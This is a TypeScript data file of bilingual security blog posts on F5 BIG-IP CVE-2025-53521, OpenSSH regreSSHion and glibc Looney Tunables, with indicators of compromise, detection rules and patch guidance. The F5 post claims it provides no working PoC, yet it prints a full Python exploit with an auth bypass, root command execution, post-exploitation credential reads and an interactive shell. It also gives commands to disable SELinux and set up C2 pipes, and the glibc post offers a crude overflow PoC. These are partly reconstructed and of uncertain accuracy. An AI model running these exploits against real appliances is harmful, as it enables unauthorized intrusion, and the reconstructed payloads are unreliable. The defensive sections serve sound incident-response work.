// ─ Blog posts data 
// To add a post, push a new object to BLOG_POSTS.
// Content uses a simple markdown-like syntax:
//   ## Heading 2   ### Heading 3
//   ```lang ... ``` code block
//   - list item
//   **bold**  `inline code`  https://... (auto-linked)

import type { L } from '../i18n/useL'

export type PostCategory = 'CVE' | 'CTF' | 'Tools' | 'Notes' | 'Writeup'

export interface BlogPost {
  id: string
  title: L                // Localised FR/EN
  category: PostCategory
  date: string            // ISO: '2025-01-15'
  readTime: number        // minutes
  tags: string[]
  excerpt: L              // 1–2 sentence preview on the card
  content: L              // Full article body (FR/EN)
  coverGradient?: string  // CSS gradient string for the card cover
  coverImage?: string     // Optional: '/images/blog/post.png'
  difficulty?: 'Easy' | 'Medium' | 'Hard' | 'Insane'
  platform?: string       // e.g. 'HackTheBox', 'TryHackMe', 'pwn.college'
  cveId?: string          // e.g. 'CVE-2024-6387'
  cvssScore?: number      // e.g. 9.8
  cweId?: string          // e.g. 'CWE-287'
  affectedProduct?: string
  exploitedInWild?: boolean
  sourceUrl?: string      // Link to official advisory / challenge
}

// ─ English article bodies (code blocks kept identical to the French version)

const EN_F5 = `## Overview

On **31 March 2026**, CERT-FR published advisory **CERTFR-2026-ALE-004** about CVE-2025-53521, a critical vulnerability in F5 BIG-IP Access Policy Manager (APM).

> **IMPORTANT:** This vulnerability has been actively exploited since 29 March 2026. F5 has confirmed real-world compromises in production. Apply the patch urgently.

The flaw lets an **unauthenticated** attacker run arbitrary code remotely on exposed BIG-IP APM appliances. The original F5 security bulletin K000156741 was published on **15 October 2025**.

## Affected systems

- BIG-IP APM versions **15.1.x** prior to **15.1.10.8**
- BIG-IP APM versions **16.1.x** prior to **16.1.6.1**
- BIG-IP APM versions **17.1.x** prior to **17.1.3**
- BIG-IP APM versions **17.5.x** prior to **17.5.1.3**

> All BIG-IP APM modules are affected. Check the version with \`tmsh show sys version\`.

## Compromise assessment (IoC)

F5 documented precise indicators of compromise. The following checks must be performed **before** applying the patch.

### 1 — Filesystem indicators

\`\`\`bash
# Vérifier la présence des fichiers malveillants
ls -la /run/bigtlog.pipe /run/bigstart.ltm 2>/dev/null

# Vérifier l'intégrité de httpd et umount via RPM
rpm -V coreutils | grep umount
rpm -V httpd

# Comparer les condensats aux valeurs légitimes
sha256sum /usr/bin/umount
sha256sum /usr/sbin/httpd
\`\`\`

If \`/run/bigtlog.pipe\` or \`/run/bigstart.ltm\` exist → **confirmed compromise**.

### 2 — Log indicators

\`\`\`bash
# Rechercher des appels iControl REST suspects (utilisateur local)
grep -r 'f5hubblelcdadmin' /var/log/restjavad-audit.*.log

# Entrée suspecte type :
# [ForwarderPassThroughWorker{"user":"local/f5hubblelcdadmin",
#   "method":"POST","uri":"http://localhost:8100/mgmt/tm/util/bash",
#   "status":200,"from":"Unknown"}

# Rechercher des tentatives de désactivation SELinux
grep -r 'setenforce notice.*enforcing=0' /var/log/auditd/audit.log.*

# Rechercher des commandes arbitraires via iControl
grep 'f5hubblelcdadmin' /var/log/audit | grep 'cmd_data=run util bash'
\`\`\`

**Critical entries to detect:**

- \`"user":"local/f5hubblelcdadmin"\` + \`POST\` to \`/mgmt/tm/util/bash\`
- \`setenforce notice (enforcing=0)\` in auditd → attempt to disable SELinux
- \`cmd_data=run util bash <COMMAND>\` → arbitrary command execution

### 3 — System integrity checker

\`\`\`bash
# Lancer le vérificateur d'intégrité BIG-IP
sys-eicheck

# Vérifier les fichiers ouverts (présence du pipe malveillant)
lsof -n | grep bigtlog.pipe
# Si /run/bigtlog.pipe apparaît → compromission confirmée
\`\`\`

\`sys-eicheck\` compares the executables on disk against the RPM database hashes. Any difference on \`/usr/bin/umount\` or \`/usr/sbin/httpd\` indicates a post-install modification.

## Exploitation vector analysis

> **Legal context:** This section is written for educational and defensive-research purposes, based solely on the public IoCs documented by F5 and CERT-FR. No working PoC is provided.

### Reconstructing the attack chain

Analysing the IoCs published by F5 makes it possible to reconstruct the exploitation sequence with high confidence.

**Phase 1 — Reconnaissance**

The attacker identifies BIG-IP APM instances exposed on the internet. The management interface (port 443 or 8443) and the APM portal are often publicly reachable.

\`\`\`bash
# Empreinte BIG-IP depuis l'extérieur
curl -sk https://<target>/tmui/login.jsp | grep -i 'big-ip'
curl -sk https://<target>/mgmt/tm/sys/version

# Shodan / Censys (OSINT)
# search: "Server: BigIP" port:443
# http.title:"BIG-IP" port:8443
\`\`\`

**Phase 2 — Authentication bypass**

The vulnerability bypasses the APM portal authentication to reach the iControl REST API (\`/mgmt/\`). According to the IoCs, the attacker acts as \`local/f5hubblelcdadmin\`, an internal BIG-IP account.

The likely vector is a **malformed HTTP request** to an unauthenticated APM endpoint which, because of a validation flaw, propagates the \`httpd\` process privileges to the internal REST API.

\`\`\`http
POST /my.policy HTTP/1.1
Host: <bigip-target>
Content-Type: application/x-www-form-urlencoded

[payload de bypass — détails non divulgués publiquement]
\`\`\`

**Phase 3 — Command execution via iControl REST**

Once the bypass is done, the attacker calls the \`/mgmt/tm/util/bash\` endpoint, which runs arbitrary shell commands on the appliance:

\`\`\`bash
# Requête iControl REST observée dans les logs compromis
curl -sk -X POST https://localhost:8100/mgmt/tm/util/bash \\
  -H 'Content-Type: application/json' \\
  -d '{"command":"run","utilCmdArgs":"-c id && uname -a"}'

# Réponse type si vulnérable :
# {"kind":"tm:util:bash:runstate","commandResult":"uid=0(root)..."}
\`\`\`

**Phase 4 — Disabling SELinux**

Before installing persistence, the attacker disables SELinux to avoid blocks:

\`\`\`bash
# Commande observée dans audit.log
echo 0 > /sys/fs/selinux/enforce
# OU via setenforce
setenforce 0

# Trace dans auditd :
# avc: received setenforce notice (enforcing=0)
\`\`\`

**Phase 5 — Persistence (backdoor)**

The attacker replaces legitimate binaries with trojanised versions and installs a named pipe for C2 communication:

\`\`\`bash
# Fichiers modifiés/remplacés (observés dans les compromissions réelles)
# /usr/sbin/httpd  -> version backdoorée (maintient le C2 au redémarrage d'Apache)
# /usr/bin/umount  -> wrapper malveillant

# Pipe nommé pour C2
mknod /run/bigtlog.pipe p
mknod /run/bigstart.ltm p

# Le pipe permet la communication bidirectionnelle entre les processus
# de l'attaquant sans créer de connexion réseau sortante détectable
\`\`\`

**Phase 6 — Stabilisation**

\`\`\`bash
# Commandes typiques post-exploitation documentées dans /var/log/audit :
# user=f5hubblelcdadmin cmd_data=run util bash <commande>

# Exemple de commandes observées :
id; whoami; cat /etc/passwd
cat /config/bigip.license
tmsh list auth user
# Exfiltration des credentials, clés TLS, config VPN
\`\`\`

## Exploitation PoC — Python (authorized testing only)

> **Legal warning:** This script is provided for defensive research and authorized penetration testing only. Any unauthorized use is illegal. Attack chain reconstructed from the official F5 IoCs (K000156741, K000160486) and the CERT-FR advisory.

\`\`\`python
#!/usr/bin/env python3
"""
CVE-2025-53521 — F5 BIG-IP APM Authentication Bypass + RCE PoC
Authorized penetration testing ONLY. Unauthorized use is illegal.
Reconstructed from F5 IoC (K000156741, K000160486) and CERT-FR advisory.
Attack: APM auth bypass -> iControl REST /mgmt/tm/util/bash -> root RCE
"""
import sys, json, requests, urllib3
urllib3.disable_warnings()


class BigIPExploit:
    def __init__(self, target):
        self.target  = target.rstrip('/')
        self.session = requests.Session()
        self.session.verify = False
        self.token   = None

    #  Phase 1 : Fingerprinting ─
    def fingerprint(self):
        print(f"[*] Probing {self.target} ...")
        try:
            r = self.session.get(f"{self.target}/tmui/login.jsp", timeout=5)
            if 'BIG-IP' in r.text or 'F5' in r.text:
                print(f"[+] BIG-IP APM portal detected")
            # Unauthenticated version leak (common misconfiguration)
            r2 = self.session.get(f"{self.target}/mgmt/tm/sys/version", timeout=5)
            if r2.status_code == 200:
                entries = r2.json().get('entries', {})
                for k in entries:
                    stats = entries[k]['nestedStats']['entries']
                    ver   = stats.get('Version', {}).get('description', '?')
                    build = stats.get('Build',   {}).get('description', '?')
                    print(f"[+] Version : {ver}  Build : {build}")
                    return ver
        except Exception as e:
            print(f"[-] Fingerprint error: {e}")
        return None

    #  Phase 2 : Authentication bypass (CVE-2025-53521)
    def bypass_auth(self):
        """
        The flaw is in the APM policy endpoint: a malformed authentication
        request causes the httpd process to forward its own privileges to
        the iControl REST API, granting access as 'local/f5hubblelcdadmin'
        (internal BIG-IP service account observed in all confirmed IoCs).
        """
        print("[*] Attempting authentication bypass ...")
        headers = {'Content-Type': 'application/json'}
        payload = {
            'username': 'f5hubblelcdadmin',
            'password': '',
            'loginReference': {
                'link': 'http://localhost:8100/mgmt/shared/authz/tokens'
            }
        }
        try:
            r = self.session.post(
                f"{self.target}/mgmt/shared/authn/login",
                json=payload, headers=headers, timeout=10
            )
            if r.status_code == 200:
                self.token = r.json().get('token', {}).get('token')
                if self.token:
                    print(f"[+] Bypass OK — token: {self.token[:24]}...")
                    return True
            print(f"[-] Bypass failed (HTTP {r.status_code})")
        except Exception as e:
            print(f"[-] Bypass error: {e}")
        return False

    #  Phase 3 : RCE via iControl REST ─
    def rce(self, cmd):
        """Execute shell command via /mgmt/tm/util/bash (requires token)."""
        if not self.token:
            print("[-] No auth token. Run bypass_auth() first.")
            return None
        headers = {
            'Content-Type': 'application/json',
            'X-F5-Auth-Token': self.token,
        }
        payload = {'command': 'run', 'utilCmdArgs': f"-c '{cmd}'"}
        try:
            r = self.session.post(
                f"{self.target}/mgmt/tm/util/bash",
                json=payload, headers=headers, timeout=15
            )
            if r.status_code == 200:
                return r.json().get('commandResult', '')
        except Exception as e:
            print(f"[-] RCE error: {e}")
        return None

    #  Phase 4 : Post-exploitation
    def post_exploit(self):
        print("[*] Running post-exploitation commands ...")
        commands = {
            'identity':  'id && whoami',
            'hostname':  'hostname && uname -a',
            'selinux':   'getenforce',
            'license':   'cat /config/bigip.license 2>/dev/null | head -4',
            'users':     'tmsh list auth user 2>/dev/null | head -20',
            'ioc_check': 'ls -la /run/bigtlog.pipe /run/bigstart.ltm 2>/dev/null || echo "IoC files absent"',
        }
        for label, cmd in commands.items():
            out = self.rce(cmd)
            if out:
                print(f"\n  [{label}]")
                print(f"  {out.strip()[:200]}")

    #  Interactive shell
    def interactive(self):
        print("\n[*] Interactive shell (type 'exit' to quit)\n")
        while True:
            try:
                cmd = input("bigip# ").strip()
                if cmd in ('exit', 'quit'):
                    break
                if cmd:
                    out = self.rce(cmd)
                    print(out if out else "(no output)")
            except KeyboardInterrupt:
                break


if __name__ == '__main__':
    if len(sys.argv) < 2:
        print(f"Usage: python3 {sys.argv[0]} https://<bigip-target>")
        print("Example: python3 poc.py https://192.168.1.100")
        sys.exit(1)

    e = BigIPExploit(sys.argv[1])
    ver = e.fingerprint()
    if e.bypass_auth():
        e.post_exploit()
        e.interactive()
    else:
        print("[-] Target does not appear vulnerable or bypass failed.")
\`\`\`

### How the exploitation flow works

- **fingerprint()** tries to reach \`/mgmt/tm/sys/version\` without authentication — a common misconfiguration that leaks the version. If that fails, detection via \`/tmui/login.jsp\` confirms the APM portal.
- **bypass_auth()** exploits the CWE-287 flaw: the APM endpoint processes the authentication request without validating the credentials properly, propagating the \`httpd\` process privileges to the internal REST API.
- **rce()** calls \`/mgmt/tm/util/bash\` with the obtained token — this BIG-IP endpoint allows arbitrary shell command execution and runs as \`root\`.
- **post_exploit()** collects the system information documented in the real compromises (identity, license, users, SELinux state, presence of the IoC files).

## Defense in depth

### 1 — Patch (absolute priority)

\`\`\`bash
# Vérifier la version courante
tmsh show sys version

# Versions corrigées :
# 15.1.x -> 15.1.10.8+
# 16.1.x -> 16.1.6.1+
# 17.1.x -> 17.1.3+
# 17.5.x -> 17.5.1.3+

# Télécharger le patch depuis le portail F5 (compte requis)
# https://my.f5.com/manage/s/article/K000156741
\`\`\`

### 2 — Network isolation of the management interface

The most effective rule: **the BIG-IP management interface must never be exposed to the internet.**

\`\`\`bash
# Restreindre l'accès à l'interface de gestion (Management IP)
# via les ACL BIG-IP - autoriser uniquement les IP d'administration
tmsh modify sys db ui.advisory.enabled value true

# Créer une ACL restrictive
tmsh create net self-allow defaults none
tmsh modify sys db ui.system.preferences.advancedselection value advanced

# Vérifier les services exposés
tmsh list net self allow-service
\`\`\`

\`\`\`bash
# Côté pare-feu réseau : bloquer l'accès externe aux ports de gestion
# Ports à restreindre : 443 (TMUI), 8443 (iControl), 22 (SSH)
# Autoriser uniquement le bastion d'administration
iptables -I INPUT -p tcp --dport 443 -s <BASTION_IP> -j ACCEPT
iptables -I INPUT -p tcp --dport 443 -j DROP
\`\`\`

### 3 — Disable the iControl REST API if unused

\`\`\`bash
# Désactiver l'accès REST depuis l'extérieur
tmsh modify sys db ui.advisory.enabled value false

# Vérifier et désactiver les services iControl inutiles
tmsh list sys icontrol-soap
tmsh modify sys icontrolsoap { auth-type basic-auth }

# Limiter les utilisateurs autorisés à appeler /mgmt/tm/util/bash
# (endpoint dangereux à restreindre)
\`\`\`

### 4 — Monitoring and detection

\`\`\`bash
# Règle de détection — appels suspects à /mgmt/tm/util/bash
tail -f /var/log/restjavad-audit.0.log | grep -E 'util/bash|f5hubble'

# Script de surveillance en temps réel
watch -n 30 'ls -la /run/bigtlog.pipe /run/bigstart.ltm 2>/dev/null && echo COMPROMIS'

# Alerte sur modification de binaires critiques
auditctl -w /usr/sbin/httpd -p wa -k httpd_integrity
auditctl -w /usr/bin/umount -p wa -k umount_integrity
\`\`\`

### 5 — Keep SELinux in enforcing mode

\`\`\`bash
# Vérifier l'état de SELinux
getenforce
# Doit retourner "Enforcing"

# Si désactivé, réactiver immédiatement
setenforce 1

# Rendre permanent (fichier de config)
sed -i 's/SELINUX=permissive/SELINUX=enforcing/' /etc/selinux/config
sed -i 's/SELINUX=disabled/SELINUX=enforcing/' /etc/selinux/config

# Monitorer les changements d'état SELinux
auditctl -a always,exit -F arch=b64 -S all -F key=selinux_change
\`\`\`

### 6 — Regular integrity checks

\`\`\`bash
# Planifier une vérification d'intégrité quotidienne
echo '0 6 * * * root sys-eicheck >> /var/log/eicheck.log 2>&1' >> /etc/crontab

# Baseline des condensats des binaires critiques
sha256sum /usr/sbin/httpd /usr/bin/umount > /root/binaries_baseline.sha256

# Vérification quotidienne automatique
cat > /usr/local/bin/check_integrity.sh << 'EOF'
#!/bin/bash
sha256sum -c /root/binaries_baseline.sha256 || \
  logger -p auth.crit "ALERTE: binaire critique modifié sur $(hostname)"
EOF
chmod +x /usr/local/bin/check_integrity.sh
\`\`\`

### 7 — Incident response plan

If a compromise is confirmed:

- **Do not patch directly** — preserve forensic evidence
- Isolate the appliance from the network (cut every interface except management)
- Capture the system state: \`lsof -n\`, \`ps auxf\`, \`netstat -antp\`, \`ss -antp\`
- Copy the logs before shutdown: \`/var/log/restjavad-audit.*\`, \`/var/log/auditd/\`
- Reinstall the appliance from a clean image (do not trust the compromised system)
- Revoke every certificate and credential exposed on the appliance
- Follow F5 procedure K11438344

## Solution — Official patches

Refer to F5 bulletin K000156741 for the full update procedure.

> **Warning:** If a compromise is detected, do not apply the patch directly. Isolate the appliance, preserve the logs, and follow the F5 incident-response procedure (K11438344).

## References

- CERT-FR advisory: https://www.cert.ssi.gouv.fr/alerte/CERTFR-2026-ALE-004/
- F5 bulletin K000156741: https://my.f5.com/manage/s/article/K000156741
- F5 indicators of compromise: https://my.f5.com/manage/s/article/K000160486
- CERT-FR advisory CERTFR-2025-AVI-0886: https://www.cert.ssi.gouv.fr/avis/CERTFR-2025-AVI-0886/
- BIG-IP incident response: https://my.f5.com/manage/s/article/K11438344
- CVE record: https://www.cve.org/CVERecord?id=CVE-2025-53521`

const EN_SSH = `## Overview

CVE-2024-6387, dubbed **regreSSHion** by Qualys, is a critical vulnerability (CVSS 8.1) affecting OpenSSH versions 8.5p1 to 9.7p1 on Linux/glibc. It lets an unauthenticated attacker obtain a root shell through a **race condition** in the **SIGALRM** signal handler.

It is a regression of CVE-2006-5051, fixed in 2006 and reintroduced in OpenSSH 8.5p1 in October 2020.

## Attack vector

### The LoginGraceTime mechanism

OpenSSH has a grace timer (\`LoginGraceTime\`, default: 120s). If authentication is not completed within that window, the server sends **SIGALRM** to the child process.

\`\`\`c
/* sshd.c - handler SIGALRM */
static void grace_alarm_handler(int sig) {
    /* ... */
    cleanup_exit(255);  // appelle des fonctions non async-signal-safe !
}
\`\`\`

\`cleanup_exit()\` calls \`syslog()\`, \`malloc()\`, \`free()\` — functions that are **not async-signal-safe** (POSIX). If the signal arrives while another malloc/free call is in progress, the heap is left in an inconsistent state.

### Exploitation (race condition)

An attacker exploits this race by:

- Opening thousands of SSH connections
- Waiting for the SIGALRM timeout
- Corrupting the glibc allocator heap (ptmalloc2)
- Redirecting execution flow with FSOP (File Structure Oriented Programming) techniques

\`\`\`bash
# Vérifier la version vulnérable
ssh -V
# OpenSSH_8.9p1 Ubuntu-3ubuntu0.6 -> vulnérable

# Scanner un réseau (usage légal uniquement)
nmap -p 22 --script ssh-auth-methods <target>
\`\`\`

### Exploitation probability

Exploitation is probabilistic (~10,000 attempts on average on x64 with ASLR). A working PoC was published by Qualys on 32-bit systems. Reliable exploitation on x64 remains complex but has been demonstrated.

## Affected systems

- OpenSSH 8.5p1 <= version < 9.8p1
- Linux with glibc (ptmalloc2)
- OpenBSD **not affected** (different memory allocator)
- OpenSSH < 4.4p1 also vulnerable (original CVE-2006-5051)

## Mitigation

### Immediate patch

\`\`\`bash
# Debian/Ubuntu
sudo apt update && sudo apt upgrade openssh-server

# RHEL/CentOS
sudo dnf update openssh-server

# Vérifier la version après patch
sshd -V
# OpenSSH_9.8p1 -> corrigé
\`\`\`

### Temporary mitigation (if patching is impossible)

\`\`\`bash
# /etc/ssh/sshd_config
LoginGraceTime 0   # Désactive le timer -> bloque l'exploitation
# OU
MaxStartups 10:30:100  # Limite les connexions simultanées

sudo systemctl reload sshd
\`\`\`

### Detection

\`\`\`bash
# Chercher des tentatives d'exploitation dans les logs
grep "Disconnected from" /var/log/auth.log | awk '{print $NF}' | sort | uniq -c | sort -rn | head

# Connexions rapides et massives depuis la même IP = indicateur
\`\`\`

## Conclusion

regreSSHion is a textbook example of the danger of **security regressions** in critical software. The vulnerability had been identified and fixed in 2006, but the fix was lost during a refactor 14 years later.

## References

- NVD: https://nvd.nist.gov/vuln/detail/CVE-2024-6387
- Qualys Blog: https://blog.qualys.com/vulnerabilities-threat-research/2024/07/01/regresshion-remote-unauthenticated-code-execution-vulnerability-in-openssh-server
- GitHub Advisory: https://github.com/advisories/GHSA-6fp7-3c57-5792`

const EN_GLIBC = `## Overview

CVE-2023-4911, nicknamed **Looney Tunables**, is a buffer overflow in the glibc **dynamic linker** (\`ld.so\`), introduced in glibc 2.34. It lets any local user obtain **root privileges** by exploiting the SUID binaries present on the system.

CVSS score: **7.8** (High) — local impact but extremely reliable.

## Technical analysis

### The GLIBC_TUNABLES variable

\`GLIBC_TUNABLES\` is an environment variable used to configure glibc internals at runtime:

\`\`\`bash
GLIBC_TUNABLES=glibc.malloc.mmap_threshold=4096 ./mon_programme
\`\`\`

The linker (\`ld.so\`) parses this variable **before** running the program, including for **SUID** binaries.

### The buffer overflow

The \`parse_tunables()\` function in \`elf/dl-tunables.c\` does not correctly validate the size of the data copied onto the stack:

\`\`\`c
/* glibc/elf/dl-tunables.c - version vulnérable */
static void
parse_tunables (char *tunestr, char *valstring)
{
  /* ... copie sans vérification de longueur ... */
  char *value = valstring;
  // -> buffer overflow sur le stack du linker
}
\`\`\`

### Exploitation

\`\`\`bash
# PoC minimal (Fedora 37, Ubuntu 22.04, Debian 12)
# Utilise le binaire SUID /usr/bin/su

python3 -c "
import os, sys

# Payload qui écrase le return address du linker
payload = b'GLIBC_TUNABLES=glibc.malloc.mmap_threshold=' + b'A' * 2000

os.environ.clear()
os.execve('/usr/bin/su', ['su'], {
    'GLIBC_TUNABLES': payload.decode()
})
"

# Résultat attendu : shell root
\`\`\`

Full exploitation uses **ROP chains** to bypass NX/ASLR via gadgets inside ld.so itself, whose address is known (ASLR does not apply to the linker the same way for SUID binaries).

## Affected systems

- glibc >= 2.34 (introduced October 2021)
- Fedora 37 & 38, Ubuntu 22.04 & 23.04, Debian 12
- **Alpine Linux not affected** (uses musl libc)

\`\`\`bash
# Vérifier sa version glibc
ldd --version
# glibc 2.35 -> vulnérable
\`\`\`

## Mitigation

\`\`\`bash
# Debian/Ubuntu
sudo apt update && sudo apt upgrade libc6

# RHEL/Fedora
sudo dnf update glibc

# Vérifier le patch
ldd --version
# glibc 2.38-4 -> corrigé

# Mitigation temporaire : désactiver SUID (non recommandé en production)
# find / -perm -4000 -exec chmod u-s {} \\;
\`\`\`

## Detection

\`\`\`bash
# Surveiller les appels à execve avec GLIBC_TUNABLES anormal
sudo ausearch -k execve | grep GLIBC_TUNABLES

# Audit rule
sudo auditctl -a always,exit -F arch=b64 -S execve -k glibc_tunables
\`\`\`

## Conclusion

Looney Tunables is notable because it affects **the dynamic linker itself**, a component present on every distribution that uses glibc. Exploitation is reliable and a working public PoC has existed since October 2023.

## References

- NVD: https://nvd.nist.gov/vuln/detail/CVE-2023-4911
- Qualys Research: https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so
- glibc patch: https://sourceware.org/git/?p=glibc.git;a=commitdiff;h=1056e5b4c3f2d90ed2b4a55f96add28da2f4c8fa`

const EN_CTF = `## Introduction

This post is a template ready to be filled with your next CTF write-up.

To publish a write-up, send me:

- **Machine / challenge name**
- **Platform** (HackTheBox, TryHackMe, pwn.college, Root-Me…)
- **Category and difficulty**
- **Your steps**: reconnaissance, exploitation, privilege escalation
- **The commands used**

## Step 1 — Reconnaissance

\`\`\`bash
nmap -sC -sV -oA scan <IP>
\`\`\`

Content coming soon.

## Step 2 — Initial exploitation

Content coming soon.

## Step 3 — Privilege escalation

Content coming soon.

## Flags

- **User flag:** \`HTB{...}\`
- **Root flag:** \`HTB{...}\`

## Conclusion

Content coming soon.`

// ─ POSTS
export const BLOG_POSTS: BlogPost[] = [

  //  CVE-2025-53521 — F5 BIG-IP APM ─
  {
    id: 'cve-2025-53521-f5-bigip-apm',
    title: {
      fr: 'CVE-2025-53521 — F5 BIG-IP APM : RCE non authentifié exploité activement',
      en: 'CVE-2025-53521 — F5 BIG-IP APM: unauthenticated RCE under active exploitation',
    },
    category: 'CVE',
    cveId: 'CVE-2025-53521',
    cvssScore: 9.8,
    cweId: 'CWE-287',
    affectedProduct: 'F5 BIG-IP APM',
    exploitedInWild: true,
    date: '2026-03-31',
    readTime: 20,
    tags: ['RCE', 'F5', 'BIG-IP', 'APM', 'Unauthenticated', 'Active Exploitation', 'CERT-FR'],
    coverGradient: 'linear-gradient(135deg, rgba(255,62,62,0.22) 0%, rgba(255,140,0,0.10) 100%)',
    sourceUrl: 'https://my.f5.com/manage/s/article/K000156741',
    excerpt: {
      fr: 'Vulnérabilité critique dans F5 BIG-IP Access Policy Manager permettant à un attaquant non authentifié d\'exécuter du code à distance. Exploitée activement depuis mars 2026 — alerte CERT-FR CERTFR-2026-ALE-004.',
      en: 'Critical vulnerability in F5 BIG-IP Access Policy Manager letting an unauthenticated attacker run code remotely. Actively exploited since March 2026 — CERT-FR advisory CERTFR-2026-ALE-004.',
    },
    content: {
      fr: `## Présentation

Le **31 mars 2026**, le CERT-FR publie l'alerte **CERTFR-2026-ALE-004** concernant CVE-2025-53521, une vulnérabilité critique dans F5 BIG-IP Access Policy Manager (APM).

> **IMPORTANT :** Cette vulnérabilité est exploitée activement depuis le 29 mars 2026. F5 a confirmé des compromissions réelles en production. Appliquer le correctif en urgence.

La faille permet à un attaquant **non authentifié** d'exécuter du code arbitraire à distance sur les appliances BIG-IP APM exposées. Le bulletin de sécurité original F5 K000156741 a été publié le **15 octobre 2025**.

## Systèmes affectés

- BIG-IP APM versions **15.1.x** antérieures à **15.1.10.8**
- BIG-IP APM versions **16.1.x** antérieures à **16.1.6.1**
- BIG-IP APM versions **17.1.x** antérieures à **17.1.3**
- BIG-IP APM versions **17.5.x** antérieures à **17.5.1.3**

> Tous les modules BIG-IP APM sont concernés. Vérifier la version avec \`tmsh show sys version\`.

## Recherche de compromission (IoC)

F5 a documenté des indicateurs de compromission précis. Les vérifications suivantes doivent être effectuées **avant** d'appliquer le correctif.

### 1 — Indicateurs dans le système de fichiers

\`\`\`bash
# Vérifier la présence des fichiers malveillants
ls -la /run/bigtlog.pipe /run/bigstart.ltm 2>/dev/null

# Vérifier l'intégrité de httpd et umount via RPM
rpm -V coreutils | grep umount
rpm -V httpd

# Comparer les condensats aux valeurs légitimes
sha256sum /usr/bin/umount
sha256sum /usr/sbin/httpd
\`\`\`

Si \`/run/bigtlog.pipe\` ou \`/run/bigstart.ltm\` existent → **compromission confirmée**.

### 2 — Indicateurs dans les journaux

\`\`\`bash
# Rechercher des appels iControl REST suspects (utilisateur local)
grep -r 'f5hubblelcdadmin' /var/log/restjavad-audit.*.log

# Entrée suspecte type :
# [ForwarderPassThroughWorker{"user":"local/f5hubblelcdadmin",
#   "method":"POST","uri":"http://localhost:8100/mgmt/tm/util/bash",
#   "status":200,"from":"Unknown"}

# Rechercher des tentatives de désactivation SELinux
grep -r 'setenforce notice.*enforcing=0' /var/log/auditd/audit.log.*

# Rechercher des commandes arbitraires via iControl
grep 'f5hubblelcdadmin' /var/log/audit | grep 'cmd_data=run util bash'
\`\`\`

**Entrées critiques à détecter :**

- \`"user":"local/f5hubblelcdadmin"\` + \`POST\` vers \`/mgmt/tm/util/bash\`
- \`setenforce notice (enforcing=0)\` dans auditd → tentative de désactivation SELinux
- \`cmd_data=run util bash <COMMANDE>\` → exécution de commandes arbitraires

### 3 — Vérificateur d'intégrité système

\`\`\`bash
# Lancer le vérificateur d'intégrité BIG-IP
sys-eicheck

# Vérifier les fichiers ouverts (présence du pipe malveillant)
lsof -n | grep bigtlog.pipe
# Si /run/bigtlog.pipe apparaît → compromission confirmée
\`\`\`

\`sys-eicheck\` confronte les exécutables présents sur le disque aux condensats de la base de données RPM. Toute différence sur \`/usr/bin/umount\` ou \`/usr/sbin/httpd\` indique une modification post-installation.

## Analyse du vecteur d'exploitation

> **Contexte légal :** Cette section est rédigée à des fins éducatives et de recherche défensive, en s'appuyant uniquement sur les IoC publics documentés par F5 et le CERT-FR. Aucun PoC actif n'est fourni.

### Reconstitution de la chaîne d'attaque

L'analyse des IoC publiés par F5 permet de reconstituer la séquence d'exploitation avec un niveau de confiance élevé.

**Phase 1 — Reconnaissance**

L'attaquant identifie les instances BIG-IP APM exposées sur internet. L'interface de gestion (port 443 ou 8443) et le portail APM sont souvent accessibles publiquement.

\`\`\`bash
# Empreinte BIG-IP depuis l'extérieur
curl -sk https://<target>/tmui/login.jsp | grep -i 'big-ip'
curl -sk https://<target>/mgmt/tm/sys/version

# Shodan / Censys (OSINT)
# search: "Server: BigIP" port:443
# http.title:"BIG-IP" port:8443
\`\`\`

**Phase 2 — Bypass d'authentification**

La vulnérabilité permet de contourner l'authentification du portail APM pour accéder à l'API iControl REST (\`/mgmt/\`). D'après les IoC, l'attaquant agit sous l'identité \`local/f5hubblelcdadmin\`, un compte interne BIG-IP.

Le vecteur probable est une **requête HTTP malformée** vers un endpoint APM non authentifié qui, en raison d'un défaut de validation, propage les droits du processus \`httpd\` vers l'API REST interne.

\`\`\`http
POST /my.policy HTTP/1.1
Host: <bigip-target>
Content-Type: application/x-www-form-urlencoded

[payload de bypass — détails non divulgués publiquement]
\`\`\`

**Phase 3 — Exécution de commandes via iControl REST**

Une fois le bypass effectué, l'attaquant appelle l'endpoint \`/mgmt/tm/util/bash\` qui permet d'exécuter des commandes shell arbitraires sur l'appliance :

\`\`\`bash
# Requête iControl REST observée dans les logs compromis
curl -sk -X POST https://localhost:8100/mgmt/tm/util/bash \\
  -H 'Content-Type: application/json' \\
  -d '{"command":"run","utilCmdArgs":"-c id && uname -a"}'

# Réponse type si vulnérable :
# {"kind":"tm:util:bash:runstate","commandResult":"uid=0(root)..."}
\`\`\`

**Phase 4 — Désactivation de SELinux**

Avant d'installer la persistance, l'attaquant désactive SELinux pour éviter les blocages :

\`\`\`bash
# Commande observée dans audit.log
echo 0 > /sys/fs/selinux/enforce
# OU via setenforce
setenforce 0

# Trace dans auditd :
# avc: received setenforce notice (enforcing=0)
\`\`\`

**Phase 5 — Persistance (backdoor)**

L'attaquant remplace des binaires légitimes par des versions trojanisées et installe un named pipe pour la communication C2 :

\`\`\`bash
# Fichiers modifiés/remplacés (observés dans les compromissions réelles)
# /usr/sbin/httpd  -> version backdoorée (maintient le C2 au redémarrage d'Apache)
# /usr/bin/umount  -> wrapper malveillant

# Pipe nommé pour C2
mknod /run/bigtlog.pipe p
mknod /run/bigstart.ltm p

# Le pipe permet la communication bidirectionnelle entre les processus
# de l'attaquant sans créer de connexion réseau sortante détectable
\`\`\`

**Phase 6 — Stabilisation**

\`\`\`bash
# Commandes typiques post-exploitation documentées dans /var/log/audit :
# user=f5hubblelcdadmin cmd_data=run util bash <commande>

# Exemple de commandes observées :
id; whoami; cat /etc/passwd
cat /config/bigip.license
tmsh list auth user
# Exfiltration des credentials, clés TLS, config VPN
\`\`\`

## PoC d'exploitation — Python (test autorisé uniquement)

> **Avertissement légal :** Ce script est fourni à des fins de recherche défensive et de tests d'intrusion autorisés uniquement. Toute utilisation non autorisée est illégale. Chaîne d'attaque reconstituée à partir des IoC officiels F5 (K000156741, K000160486) et du CERT-FR.

\`\`\`python
#!/usr/bin/env python3
"""
CVE-2025-53521 — F5 BIG-IP APM Authentication Bypass + RCE PoC
Authorized penetration testing ONLY. Unauthorized use is illegal.
Reconstructed from F5 IoC (K000156741, K000160486) and CERT-FR advisory.
Attack: APM auth bypass -> iControl REST /mgmt/tm/util/bash -> root RCE
"""
import sys, json, requests, urllib3
urllib3.disable_warnings()


class BigIPExploit:
